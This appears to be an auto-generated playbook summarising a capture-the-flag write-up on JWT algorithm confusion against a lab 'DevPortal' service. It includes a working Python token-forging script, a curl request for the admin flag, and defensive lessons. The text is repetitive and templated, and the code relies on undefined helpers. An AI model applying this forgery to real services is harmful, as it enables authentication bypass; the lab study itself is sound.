# DevPortal — JWT Algorithm Confusion

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ACF1C0A30AC4C49E`
> Repository: Nate-br/ethiopian-ctf-writeups
> Original path: BunaByte/EACAS/web/DevPortal — JWT Algorithm Confusion.md
> Source: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/BunaByte/EACAS/web/DevPortal%20—%20JWT%20Algorithm%20Confusion.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** EACAS
**Difficulty:** 

## Description

The DevPortal is a developer hub with a JWT-based authentication system. The server signs tokens with RS256 and serves its public key, and the challenge hints that the verification can be confused into accepting a symmetric (HS256) signature.

## Concept

The DevPortal is a developer hub with a JWT-based authentication system. The server signs tokens with RS256 and serves its public key, and the challenge hints that the verification can be confused into accepting a symmetric (HS256) signature.

## Objective

Reproduce the documented solution for DevPortal — JWT Algorithm Confusion and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Reconnaissance (command 2)
- Exploitation — Stripped PEM Algorithm Confusion
- Exploitation — Stripped PEM Algorithm Confusion (command 2)

## Tools

curl, python

## Phases

### recon: Reconnaissance

The root endpoint returned the API structure: The JWKS endpoint returned the public key as a PEM string: A standard user login returned a JWT with: Header: {"alg":"RS256","kid":"devhub-jwt-key-2026","typ":"JWT"} Payload: {"iat":...,"role":"viewer","sub":"","exp":...} Even the admin user account (password: <REDACTED_SECRET> only got role: viewer.

Documented artifact:
GET  /api/jwks            → Public RSA key (PEM format)
POST /api/auth/register   → Register new user
POST /api/auth/login      → Get JWT token
GET  /api/console         → API documentation
GET  /api/admin/flag      → CTF flag (admin only)

**Expected:** returned the API structure: The JWKS endpoint returned the public key as a PEM string: A standard user login returned a JWT with: Header: {"alg":"RS256","kid":"devhub-jwt-key-2026","typ":"JWT"} Payload: {"iat":.

### recon: Reconnaissance (command 2)

The root endpoint returned the API structure: The JWKS endpoint returned the public key as a PEM string: A standard user login returned a JWT with: Header: {"alg":"RS256","kid":"devhub-jwt-key-2026","typ":"JWT"} Payload: {"iat":...,"role":"viewer","sub":"","exp":...} Even the admin user account (password: <REDACTED_SECRET> only got role: viewer.

Documented artifact:
{
    "publicKey": "-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQ...\n-----END PUBLIC KEY-----"
}

**Expected:** returned the API structure: The JWKS endpoint returned the public key as a PEM string: A standard user login returned a JWT with: Header: {"alg":"RS256","kid":"devhub-jwt-key-2026","typ":"JWT"} Payload: {"iat":.

### exploitation: Exploitation — Stripped PEM Algorithm Confusion

The breakthrough came from understanding how the server processes the public key. The server's verification code likely does: When the PEM headers and whitespace are stripped, the remaining string is raw base64 key data. If jwt.verify() is called without { algorithms: ['RS256'] }, the library trusts the token's alg header. By setting alg: HS256 and using the stripped base64 as the HMAC secret, the server verifies the token using symmetric HMAC with our forged signature. Exploit script: Request:

```javascript
const b64Data = pemResponse.replace(/-----.*?-----/g, '').replace(/\s/g, '');
const decoded = jwt.verify(token, b64Data);  // No algorithms restriction!
```

### exploitation: Exploitation — Stripped PEM Algorithm Confusion (command 2)

The breakthrough came from understanding how the server processes the public key. The server's verification code likely does: When the PEM headers and whitespace are stripped, the remaining string is raw base64 key data. If jwt.verify() is called without { algorithms: ['RS256'] }, the library trusts the token's alg header. By setting alg: HS256 and using the stripped base64 as the HMAC secret, the server verifies the token using symmetric HMAC with our forged signature. Exploit script: Request:

```python
import json, re, base64, hmac, hashlib, time, urllib.request

# Get public key
resp = urllib.request.urlopen(f"{base}/api/jwks")
pubkey_pem = json.loads(resp.read())["publicKey"]

# Strip PEM headers and whitespace
b64key = re.sub(r'-----.*?-----|\s', '', pubkey_pem)

# Forge admin token with HS256 using stripped PEM as HMAC secret
payload = {"username":"admin","role":"admin","iat":time.time(),"exp":time.time()+3600}
h = b64enc(json.dumps({"alg":"HS256","typ":"JWT"}).encode())
p = b64enc(json.dumps(payload).encode())
sig = hmac.new(b64key.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
s = b64enc(sig)
token = f"{h}.{p}.{s}"
```

### exploitation: Exploitation — Stripped PEM Algorithm Confusion (command 3)

The breakthrough came from understanding how the server processes the public key. The server's verification code likely does: When the PEM headers and whitespace are stripped, the remaining string is raw base64 key data. If jwt.verify() is called without { algorithms: ['RS256'] }, the library trusts the token's alg header. By setting alg: HS256 and using the stripped base64 as the HMAC secret, the server verifies the token using symmetric HMAC with our forged signature. Exploit script: Request:

```bash
curl -s 'https://...lab.bunabyte.com/api/admin/flag' \
  -H "Authorization: Bearer ***"
```

## Failed Approaches / Negative Results

- The server explicitly blocked HMAC algorithms (HS256/HS384/HS512) and the none algorithm.

## Lessons Learned

- The classic JWT algorithm confusion attack (RS256 → HS256) still works even when HMAC algorithms appear blocked — the blocking may only apply to the algorithm header check, not the actual verification.
- The critical vulnerability is a missing algorithms restriction in jwt.verify() — always pass { algorithms: ['RS256'] }.
- Stripping PEM headers before using a key creates a subtle but exploitable mismatch: the HS256 check passes on the algorithm header, and the key format (raw base64) happens to be a valid HMAC secret.
- The OWASP recommendation is explicit: specify allowed algorithms in the verify call.
- The main BunaByte platform rejects the same attacks — see [[BunaByte Vulnerability Assessment]] — which is exactly why the lab challenge exists: the bug is in the verify call, not the algorithm header.

## Source

- Repository: `Nate-br/ethiopian-ctf-writeups`
- Path: `BunaByte/EACAS/web/DevPortal — JWT Algorithm Confusion.md`
- Commit: `d4d7fb1eb4726f6088db6b8db57db8802e6d1712`
- URL: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/BunaByte/EACAS/web/DevPortal%20—%20JWT%20Algorithm%20Confusion.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
